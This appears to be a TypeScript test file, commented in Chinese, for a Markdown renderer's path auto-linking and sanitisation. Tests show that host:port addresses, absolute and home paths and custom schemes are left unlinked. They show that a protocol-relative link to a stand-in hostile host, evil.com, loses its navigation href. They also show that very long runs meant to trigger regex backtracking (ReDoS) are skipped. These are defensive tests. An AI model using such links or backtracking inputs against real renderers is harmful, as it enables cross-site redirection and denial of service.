  // ---- v3 host:port 禁区 ----

  it('host:port 无 scheme 地址禁区：localhost:8080/docs', () => {
    const html = renderMarkdownHtml('服务 localhost:8080/docs/report.md 在跑')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('localhost:8080/docs/report.md')
  })

  it('host:port 无 scheme 地址禁区：127.0.0.1:8000/README.md', () => {
    const html = renderMarkdownHtml('服务 127.0.0.1:8000/README.md 在跑')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('host:port 禁区：行内码 [::1]:8080/a.md', () => {
    const html = renderMarkdownHtml('服务 `[::1]:8080/a.md` 在跑')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  // ---- v3 丢头尾巴：POSIX/UNC/home 词头的相对命中不成链 ----

  it('POSIX 绝对路径词头：/home/user/proj/a.md 不成链（尾巴丢头）', () => {
    const html = renderMarkdownHtml('配置在 /home/user/proj/a.md 看下')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('/home/user/proj/a.md')
  })

  it('UNC 词头：//server/share/x.md 不成链', () => {
    const html = renderMarkdownHtml('共享在 //server/share/x.md 看下')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('home 词头：~/docs/a.md 不成链', () => {
    const html = renderMarkdownHtml('笔记在 ~/docs/a.md 看下')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('省略号前缀照常成链：…/docs/a.md → docs/a.md（尾巴本身是合法相对路径）', () => {
    const html = renderMarkdownHtml('配置见 …/docs/a.md 那份')
    expect(paths(html)).toEqual(['docs/a.md'])
  })

  it('变量前缀照常成链：${WS}/docs/a.md → docs/a.md', () => {
    const html = renderMarkdownHtml('配置见 ${WS}/docs/a.md 那份')
    expect(paths(html)).toEqual(['docs/a.md'])
  })

  it('设备路径 \\?\\C:\\x.md：盘符命中带根，不受丢头尾巴规则影响', () => {
    // markdown 反转义后文本为 \?\C:\x.md——盘符命中 C:\x.md 自带根，
    // isAbsoluteHeadTail 只对相对形态生效。
    const html = renderMarkdownHtml('设备路径 \\\\?\\C:\\x.md 打开')
    expect(paths(html)).toEqual(['C:\\x.md'])
  })

  // ---- v3 词首单字母:// = 盘符形态（恢复旧行为）----

  it('C://Temp/a.md：单字母+:// 按盘符成链', () => {
    const html = renderMarkdownHtml('文件在 C://Temp/a.md')
    expect(paths(html)).toEqual(['C://Temp/a.md'])
  })

  it('多字符 scheme 紧贴盘符：xxC:\\Temp\\a.md 整段落禁区不成链（词中盘符退化，取舍披露）', () => {
    // xx 尾接 C: 构成合法 scheme 形态（xxC:），URL 结构段整段占位后非
    // http(s)/ftp → 禁区；代价是词中紧贴的盘符路径不再单独成链。
    const html = renderMarkdownHtml('标识 xxC:\\Temp\\a.md 特殊')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
    expect(html).toContain('xxC:\\Temp\\a.md')
  })

  it('多字符 scheme 紧贴盘符：v1C:\\x.md 不成链', () => {
    const html = renderMarkdownHtml('标识 v1C:\\x.md 特殊')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('多字符 scheme 单分隔符：AB:/x.md 禁区不成链', () => {
    const html = renderMarkdownHtml('标识 AB:/x.md 特殊')
    expect(paths(html)).toEqual([])
    expect(html).not.toContain('href=')
  })

  it('非 scheme 前缀紧贴盘符仍成链：1C:\\Temp\\a.md、=C:\\Temp\\a.md', () => {
    // 数字/符号起头不成 scheme（scheme 首字符必须是字母）——盘符命中照常。
    const a = renderMarkdownHtml('版本 1C:\\Temp\\a.md 记录')
    expect(paths(a)).toEqual(['C:\\Temp\\a.md'])
    const b = renderMarkdownHtml('赋值 =C:\\Temp\\a.md 记录')
    expect(paths(b)).toEqual(['C:\\Temp\\a.md'])
  })

  // ---- v3 href 侧（authored 链接，normalizeAnchors 契约）----

  it('authored host:port 死锚（[x](localhost:8080/docs)）：DOMPurify 摘 href 后解包', () => {
    const html = renderMarkdownHtml('[x](localhost:8080/docs)')
    expect(html).not.toContain('<a')
    expect(html).not.toContain('href=')
    expect(html).toContain('x')
  })

  it('authored 自定义 scheme 死锚（[应用](myapp://open)）：解包为纯文本', () => {
    const html = renderMarkdownHtml('[应用](myapp://open/settings)')
    expect(html).not.toContain('<a')
    expect(html).not.toContain('href=')
    expect(html).toContain('应用')
  })

  it('authored 盘符链接（[打开](C:\\Temp\\a.md)）：href 被 DOMPurify 摘只剩 label（HEAD 起即如此，已知边界）', () => {
    const html = renderMarkdownHtml('[打开](C:\\Temp\\a.md)')
    expect(html).not.toContain('href=')
    expect(html).not.toContain('data-path')
    expect(html).toContain('打开')
  })

  it('authored 协议相对链接（[x](//evil.com/file.md)）：收编 file-link 消灭跨站导航面', () => {
    // 非字母起头 href 能穿过 DOMPurify；href 在场=页面导航面（跨站跳转），
    // 收编即消灭（HEAD 起既有行为，与 origin 绝对路径同臂）——点击走
    // fs.open 对工作区外路径诚实报错兜底，不做页面导航。
    const html = renderMarkdownHtml('[x](//evil.com/file.md)')
    expect(paths(html)).toEqual(['//evil.com/file.md'])
    expect(html).not.toContain('href=')
    expect(html).not.toContain('target="_blank"')
  })

  it('authored POSIX 绝对路径（[配置](/home/user/proj/a.md)）：收编消灭同源路由导航面', () => {
    const html = renderMarkdownHtml('[配置](/home/user/proj/a.md)')
    expect(paths(html)).toEqual(['/home/user/proj/a.md'])
    expect(html).not.toContain('href=')
  })

  it('authored home 词头（[笔记](~/docs/a.md)）：收编消灭相对路由导航面', () => {
    const html = renderMarkdownHtml('[笔记](~/docs/a.md)')
    expect(paths(html)).toEqual(['~/docs/a.md'])
    expect(html).not.toContain('href=')
  })
})

// ---- ReDoS 防线（BUG-20261229-012：回溯型扫描的超长无分隔 run 诚实跳过）----
// 行为钉（不测墙钟——CI 计时必抖）：run 闸 trip ⇒ 节点不成链且文本原样；
// 闸不 trip ⇒ 合法路径照常成链。复杂度证据（node 实测，exact 4×/倍增）在
// docs/BUG_FIX/BUG-20261229-012。
describe('renderMarkdownHtml ReDoS 防线（BUG-20261229-012）', () => {
  const paths = (html: string) => [...html.matchAll(/data-path="([^"]*)"/g)].map((m) => m[1])

  it('超长无分隔 run（>512）节点整段诚实跳过：不成链、文本原样保留', () => {
    const html = renderMarkdownHtml('x'.repeat(2000) + ' docs/总结.md', { breaks: true })
    expect(html).not.toContain('<a')
    expect(html).toContain('docs/总结.md')
  })

  it('超长 CJK run 同样跳过（中文退化重复输出是本项目高概率触发面）', () => {
    // 裸名 token 用 ASCII（arm3 字符类如此）：无 run 闸时 report.md 本应成链，
    // 闸 trip 后整节点诚实跳过。
    const html = renderMarkdownHtml('重'.repeat(2000) + ' report.md', { breaks: true })
    expect(paths(html)).toEqual([])
    expect(html).toContain('report.md')
  })

  it('run ≤ 上限的合法路径照常成链（边界不误伤）', () => {
    const html = renderMarkdownHtml('a'.repeat(511) + ' docs/总结.md', { breaks: true })
    expect(paths(html)).toEqual(['docs/总结.md'])
  })

  it('超长 run 节点内的 URL（行内代码形态，autolink 不接手）同样诚实跳过', () => {
    const html = renderMarkdownHtml('`https://example.com/' + 'y'.repeat(2000) + '`')
    expect(html).not.toContain('href=')
    expect(html).toContain('example.com')
  })

  it('超长混合词头（标点打断 run 不打断词）回走封顶：保守不成链、文本保留', () => {
    const html = renderMarkdownHtml('中文，'.repeat(200) + '~/a.md')
    expect(paths(html)).toEqual([])
    expect(html).toContain('a.md')
  })
})
